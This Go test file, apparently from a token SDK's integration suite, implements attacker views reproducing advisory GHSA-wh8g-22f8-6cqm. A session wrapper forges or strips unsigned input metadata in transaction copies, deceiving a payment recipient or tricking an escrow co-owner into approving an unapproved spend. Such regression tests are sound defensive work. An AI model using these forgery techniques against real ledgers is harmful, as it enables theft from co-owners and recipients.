/*
Copyright IBM Corp. All Rights Reserved.

SPDX-License-Identifier: Apache-2.0
*/

package views

import (
	"context"
	"crypto/sha256"
	"encoding/binary"
	"encoding/json"
	"math"
	"strings"
	"time"

	token2 "github.com/LFDT-Panurus/panurus/token"
	"github.com/LFDT-Panurus/panurus/token/driver"
	"github.com/LFDT-Panurus/panurus/token/services/ttx"
	"github.com/LFDT-Panurus/panurus/token/services/ttx/multisig"
	jsession "github.com/LFDT-Panurus/panurus/token/services/utils/json/session"
	"github.com/LFDT-Panurus/panurus/token/token"
	"github.com/hyperledger-labs/fabric-smart-client/integration/assert"
	"github.com/hyperledger-labs/fabric-smart-client/pkg/errors"
	"github.com/hyperledger-labs/fabric-smart-client/platform/view"
	"github.com/hyperledger-labs/fabric-smart-client/platform/view/services/endpoint"
	"github.com/hyperledger-labs/fabric-smart-client/platform/view/services/id"
	"github.com/hyperledger-labs/fabric-smart-client/platform/view/services/sig"
)

// Attacker-only views for GHSA-wh8g-22f8-6cqm.
//
// The input token IDs in the request metadata are not signed. These views build an honest
// transaction: honest actions, signatures, audit and ledger request. They change one field,
// the input token ID in the metadata of the copy sent to the victim. The victim runs the
// stock responders (AcceptCashView, MultiSigAcceptSpendView).

// mutateTransferInputMetadata unmarshals raw, runs fn on the specified transfer action's
// input metadata slice, and re-marshals the transaction without re-filtering.
func mutateTransferInputMetadata(context view.Context, raw []byte, action, input int, fn func(inputs []*driver.TransferInputMetadata)) ([]byte, error) {
	tx, err := ttx.NewTransactionFromBytes(context, raw)
	if err != nil {
		return nil, errors.Wrap(err, "failed unmarshalling transaction")
	}
	meta := tx.TokenRequest.Metadata
	if meta == nil || action < 0 || action >= len(meta.Actions) || meta.Actions[action] == nil || meta.Actions[action].TransferMetadata == nil {
		return nil, errors.Errorf("action [%d] is not a transfer", action)
	}
	inputs := meta.Actions[action].TransferMetadata.Inputs
	if input < 0 || input >= len(inputs) || inputs[input] == nil {
		return nil, errors.Errorf("action [%d] has no input [%d]", action, input)
	}
	fn(inputs)

	// no enrollment IDs: the copy is not filtered again
	return tx.Bytes(context.Context())
}

// forgeInputID returns raw, a marshalled transaction, with the metadata ID of input
// of action set to forged.
func forgeInputID(context view.Context, raw []byte, action, input int, forged *token.ID) ([]byte, error) {
	return mutateTransferInputMetadata(context, raw, action, input, func(inputs []*driver.TransferInputMetadata) {
		inputs[input].TokenID = forged
	})
}

// stripInputSenders returns raw with the metadata Senders of input of action blanked,
// leaving its TokenID untouched.
func stripInputSenders(context view.Context, raw []byte, action, input int) ([]byte, error) {
	return mutateTransferInputMetadata(context, raw, action, input, func(inputs []*driver.TransferInputMetadata) {
		inputs[input].Senders = nil
	})
}

// stripInputMetadata returns raw with both TokenID and Senders of input of action blanked.
func stripInputMetadata(context view.Context, raw []byte, action, input int) ([]byte, error) {
	return mutateTransferInputMetadata(context, raw, action, input, func(inputs []*driver.TransferInputMetadata) {
		inputs[input] = &driver.TransferInputMetadata{}
	})
}

// forgeInputSender returns raw with the metadata Senders of input of action replaced by
// senderID/auditInfo, leaving its TokenID untouched.
func forgeInputSender(context view.Context, raw []byte, action, input int, senderID token2.Identity, auditInfo []byte) ([]byte, error) {
	return mutateTransferInputMetadata(context, raw, action, input, func(inputs []*driver.TransferInputMetadata) {
		inputs[input].Senders = []*driver.AuditableIdentity{{Identity: senderID, AuditInfo: auditInfo}}
	})
}

// ForgedPayment is a payment whose recipient receives a forged input ID.
type ForgedPayment struct {
	// Auditor is the name of the auditor that must approve the operation
	Auditor string
	// Wallet is the wallet of the tokens to transfer
	Wallet string
	// Type of the tokens to transfer
	Type token.Type
	// Amount to transfer
	Amount uint64
	// Recipient is the FSC node of the recipient
	Recipient view.Identity
	// RecipientEID is the enrollment ID of the recipient
	RecipientEID string
	// TMSID is the TMS to pick in case of multiple TMSIDs
	TMSID *token2.TMSID
	// ForgedInputID replaces the ID of the first input in the metadata sent to the recipient.
	// Nil sends the honest copy.
	ForgedInputID *token.ID
}

// ForgedPaymentView pays the recipient and sends it the forged copy.
// It distributes the transaction itself: the stock distribution cannot alter a copy.
type ForgedPaymentView struct {
	*ForgedPayment
}

func (p *ForgedPaymentView) Call(context view.Context) (any, error) {
	recipient, err := ttx.RequestRecipientIdentity(context, p.Recipient, ServiceOpts(p.TMSID)...)
	assert.NoError(err, "failed getting recipient")

	idProvider, err := id.GetService(context)
	assert.NoError(err, "failed getting id provider")
	tx, err := ttx.NewAnonymousTransaction(context, TxOpts(p.TMSID, ttx.WithAuditor(idProvider.Identity(p.Auditor)))...)
	assert.NoError(err, "failed creating transaction")

	senderWallet := ttx.GetWallet(context, p.Wallet, ServiceOpts(p.TMSID)...)
	assert.NotNil(senderWallet, "sender wallet [%s] not found", p.Wallet)
	assert.NoError(tx.Transfer(context.Context(), senderWallet, p.Type, []uint64{p.Amount}, []view.Identity{view.Identity(recipient)}), "failed adding transfer action")

	// honest signatures, audit and approval; distribution is done below
	_, err = context.RunView(ttx.NewCollectEndorsementsView(tx, ttx.WithSkipDistributeEnv()))
	assert.NoError(err, "failed to collect endorsements")
	assert.NoError(ttx.StoreTransactionRecords(context, tx), "failed storing transaction records")

	// the copy for the recipient: metadata filtered as in the stock distribution
	raw, err := tx.Bytes(context.Context(), p.RecipientEID)
	assert.NoError(err, "failed marshalling the recipient copy")
	if p.ForgedInputID != nil {
		raw, err = forgeInputID(context, raw, 0, 0, p.ForgedInputID)
		assert.NoError(err, "failed forging the recipient copy")
	}

	session, err := context.GetSession(context.Initiator(), p.Recipient)
	assert.NoError(err, "failed getting session")
	ts := jsession.NewTypedSession(context, session)
	assert.NoError(ts.SendTyped(context.Context(), &ttx.TransactionPayload{Raw: raw}, ttx.TypeTransaction), "failed sending transaction")
	// the recipient answers with its acknowledgment only if it accepts the copy
	var ack ttx.SignaturePayload
	assert.NoError(ts.ReceiveTypedWithTimeout(ttx.TypeSignature, &ack, time.Minute), "recipient did not accept the transaction")

	// verify and record the ack, over the ackMessage digest of the copy the recipient got, as the stock distribution does
	es, err := endpoint.GetService(context)
	assert.NoError(err, "failed getting endpoint service")
	longTerm, _, _, err := es.Resolve(context.Context(), p.Recipient)
	assert.NoError(err, "failed resolving the recipient")
	sigService, err := sig.GetService(context)
	assert.NoError(err, "failed getting sig service")
	verifier, err := sigService.GetVerifier(longTerm)
	assert.NoError(err, "failed getting verifier")
	assert.NoError(verifier.Verify(forgedAckMessage(tx.TMSID(), tx.ID(), raw), ack.Signature), "failed verifying the acknowledgment")
	assert.NoError(ttx.Get(context, tx.TMS).AppendTransactionEndorseAck(context.Context(), tx.ID(), longTerm, ack.Signature), "failed recording the acknowledgment")

	_, err = context.RunView(ttx.NewOrderingAndFinalityView(tx))
	assert.NoError(err, "failed asking ordering")

	return tx.ID(), nil
}

type ForgedPaymentViewFactory struct{}

func (f *ForgedPaymentViewFactory) NewView(in []byte) (view.View, error) {
	v := &ForgedPaymentView{ForgedPayment: &ForgedPayment{}}
	assert.NoError(json.Unmarshal(in, v.ForgedPayment), "failed unmarshalling input")

	return v, nil
}

// ForgedEscrowSpend modes for co-owner metadata-hiding regression tests.
const (
	EscrowForgeModeID               = "id"
	EscrowForgeModeStripSenders     = "stripSenders"
	EscrowForgeModeStripInput       = "stripInput"
	EscrowForgeModeForgeSender      = "forgeSender"
	EscrowForgeModeHideSecondAction = "hideSecondAction"
)

// ForgedEscrowSpend spends two escrows co-owned with the victim, while the victim is
// asked to approve one of them.
type ForgedEscrowSpend struct {
	// Auditor is the name of the auditor that must approve the operation
	Auditor string
	// Wallet is the wallet that holds the escrows
	Wallet string
	// Type of the escrowed tokens
	Type token.Type
	// ApprovedAmount identifies the escrow named in the spend request
	ApprovedAmount uint64
	// TargetAmount identifies the other escrow, the one the victim never approved.
	// Zero spends the approved escrow only.
	TargetAmount uint64
	// Recipient is the FSC node that receives the tokens
	Recipient view.Identity
	// TMSID is the TMS to pick in case of multiple TMSIDs
	TMSID *token2.TMSID
	// Forge makes the metadata sent to the co-owner name the approved escrow as the
	// second input (equivalent to ForgeMode = EscrowForgeModeID)
	Forge bool
	// ForgeMode selects the metadata manipulation sent to the co-owner on signature requests.
	ForgeMode string
}

// ForgedEscrowSpendView is the escrow spend of a co-owner that cheats the other co-owner.
type ForgedEscrowSpendView struct {
	*ForgedEscrowSpend
}

func (s *ForgedEscrowSpendView) Call(context view.Context) (any, error) {
	serviceOpts := ServiceOpts(s.TMSID)
	recipient, err := ttx.RequestRecipientIdentity(context, s.Recipient, serviceOpts...)
	assert.NoError(err, "failed getting recipient")

	spendWallet := multisig.GetWallet(context, s.Wallet, serviceOpts...)
	assert.NotNil(spendWallet, "wallet [%s] not found", s.Wallet)
	escrows, err := multisig.Wallet(context, spendWallet).ListTokens(context.Context())
	assert.NoError(err, "failed to fetch multisig tokens")
	approved := s.find(escrows, s.ApprovedAmount)
	assert.NotNil(approved, "no escrow of [%d]", s.ApprovedAmount)

	// the co-owner is asked to spend the approved escrow
	_, err = context.RunView(multisig.NewRequestSpendView(approved, serviceOpts...))
	assert.NoError(err, "failed to request spend")

	idProvider, err := id.GetService(context)
	assert.NoError(err, "failed getting id provider")
	tx, err := ttx.NewAnonymousTransaction(context, TxOpts(s.TMSID, ttx.WithAuditor(idProvider.Identity(s.Auditor)))...)
	assert.NoError(err, "failed to create a multisig transaction")

	mode := s.ForgeMode
	if mode == "" && s.Forge {
		mode = EscrowForgeModeID
	}

	// the transaction spends the approved escrow, and the target one if any
	amount, ids := s.ApprovedAmount, []*token.ID{&approved.Id}
	var target *token.UnspentToken
	if s.TargetAmount != 0 {
		target = s.find(escrows, s.TargetAmount)
		assert.NotNil(target, "no escrow of [%d]", s.TargetAmount)
		amount, ids = amount+s.TargetAmount, append(ids, &target.Id)
	}
	if mode == EscrowForgeModeHideSecondAction {
		assert.NotNil(target, "hideSecondAction needs two escrows")
		assert.NoError(tx.Transfer(context.Context(), spendWallet, s.Type, []uint64{s.ApprovedAmount}, []view.Identity{view.Identity(recipient)}, token2.WithTokenIDs(&approved.Id)), "failed adding first spend")
		assert.NoError(tx.Transfer(context.Context(), spendWallet, s.Type, []uint64{s.TargetAmount}, []view.Identity{view.Identity(recipient)}, token2.WithTokenIDs(&target.Id)), "failed adding second spend")
	} else {
		assert.NoError(tx.Transfer(context.Context(), spendWallet, s.Type, []uint64{amount}, []view.Identity{view.Identity(recipient)}, token2.WithTokenIDs(ids...)), "failed adding a spend")
	}

	// Only the signature requests change; signatures, audit and ledger request are honest.
	var collect view.View = ttx.NewCollectEndorsementsView(tx)
	endorse := func() (any, error) { return context.RunView(collect) }
	if mode != "" {
		assert.True(len(ids) == 2, "forging needs two escrows")
		var forgeFn func(raw []byte) ([]byte, error)
		switch mode {
		case EscrowForgeModeID:
			forgeFn = func(raw []byte) ([]byte, error) {
				return forgeInputID(context, raw, 0, 1, ids[0])
			}
		case EscrowForgeModeStripSenders:
			forgeFn = func(raw []byte) ([]byte, error) {
				return stripInputSenders(context, raw, 0, 1)
			}
		case EscrowForgeModeStripInput:
			forgeFn = func(raw []byte) ([]byte, error) {
				return stripInputMetadata(context, raw, 0, 1)
			}
		case EscrowForgeModeForgeSender:
			ownerWallet := ttx.GetWallet(context, s.Wallet, serviceOpts...)
			assert.NotNil(ownerWallet, "owner wallet [%s] not found", s.Wallet)
			attackerID, err := ownerWallet.GetRecipientIdentity(context.Context())
			assert.NoError(err, "failed getting attacker identity")
			attackerAuditInfo, err := ownerWallet.GetAuditInfo(context.Context(), attackerID)
			assert.NoError(err, "failed getting attacker audit info")
			forgeFn = func(raw []byte) ([]byte, error) {
				return forgeInputSender(context, raw, 0, 1, attackerID, attackerAuditInfo)
			}
		case EscrowForgeModeHideSecondAction:
			forgeFn = func(raw []byte) ([]byte, error) {
				return stripInputMetadata(context, raw, 1, 0)
			}
		default:
			assert.Fail("unknown forge mode [%s]", mode)
		}
		endorse = func() (any, error) {
			return collect.Call(&forgingContext{viewContext: context, forge: forgeFn})
		}
	}
	_, err = endorse()
	assert.NoError(err, "failed to collect endorsements on multisig transaction")

	_, err = context.RunView(ttx.NewOrderingAndFinalityView(tx))
	assert.NoError(err, "failed to commit multisig transaction")

	return tx.ID(), nil
}

func (s *ForgedEscrowSpendView) find(escrows *token.UnspentTokens, amount uint64) *token.UnspentToken {
	want := token.NewQuantityFromUInt64(amount).Hex()
	for i := range escrows.Count() {
		tok := escrows.At(i)
		if tok.Type == s.Type && strings.EqualFold(tok.Quantity, want) {
			return tok
		}
	}

	return nil
}

// forgedAckMessage matches token/services/ttx.ackMessage so ForgedPaymentView verifies
// the recipient's domain-separated acknowledgement digest.
func forgedAckMessage(tmsID token2.TMSID, txID string, raw []byte) []byte {
	h := sha256.New()
	h.Write([]byte("panurus/ttx/ack/v1"))
	for _, f := range []string{tmsID.Network, tmsID.Channel, tmsID.Namespace, txID} {
		if len(f) > math.MaxUint32 {
			panic("forgedAckMessage field length exceeds uint32")
		}
		var l [4]byte
		binary.BigEndian.PutUint32(l[:], uint32(len(f))) //nolint:gosec // length is bounded by math.MaxUint32 above
		h.Write(l[:])
		h.Write([]byte(f))
	}
	rh := sha256.Sum256(raw)
	h.Write(rh[:])

	return h.Sum(nil)
}

type ForgedEscrowSpendViewFactory struct{}

func (f *ForgedEscrowSpendViewFactory) NewView(in []byte) (view.View, error) {
	v := &ForgedEscrowSpendView{ForgedEscrowSpend: &ForgedEscrowSpend{}}
	assert.NoError(json.Unmarshal(in, v.ForgedEscrowSpend), "failed unmarshalling input")

	return v, nil
}

// forgingContext hands out sessions that rewrite the signature requests sent through them.
// Every other call goes to the wrapped context.
// viewContext names the embedded context, so that its Context method is still promoted.
type viewContext = view.Context

type forgingContext struct {
	viewContext
	forge func(tx []byte) ([]byte, error)
}

func (c *forgingContext) GetSession(caller view.View, party view.Identity, boundToViews ...view.View) (view.Session, error) {
	s, err := c.viewContext.GetSession(caller, party, boundToViews...)
	if err != nil {
		return nil, err
	}

	return &forgingSession{Session: s, forge: c.forge}, nil
}

type forgingSession struct {
	view.Session
	forge func(tx []byte) ([]byte, error)
}

// Send rewrites the transaction of a signature request. Any other message goes unchanged.
func (s *forgingSession) Send(ctx context.Context, payload []byte) error {
	env, err := jsession.UnwrapEnvelope(payload, ttx.TypeSignatureRequest)
	if err != nil {
		return s.Session.Send(ctx, payload)
	}
	request := &ttx.SignatureRequest{}
	if err := json.Unmarshal(env.Body, request); err != nil {
		return errors.Wrap(err, "failed unmarshalling signature request")
	}
	if request.TX, err = s.forge(request.TX); err != nil {
		return errors.Wrap(err, "failed forging signature request")
	}
	forged, err := jsession.WrapEnvelope(request, ttx.TypeSignatureRequest)
	if err != nil {
		return err
	}
	raw, err := json.Marshal(forged)
	if err != nil {
		return errors.Wrap(err, "failed marshalling envelope")
	}

	return s.Session.Send(ctx, raw)
}

// Version forwards to the wrapped session, to keep the negotiated formats.
func (s *forgingSession) Version(ctx context.Context, component string) (uint32, bool, error) {
	if vs, ok := s.Session.(view.VersionedSession); ok {
		return vs.Version(ctx, component)
	}

	return 0, false, nil
}
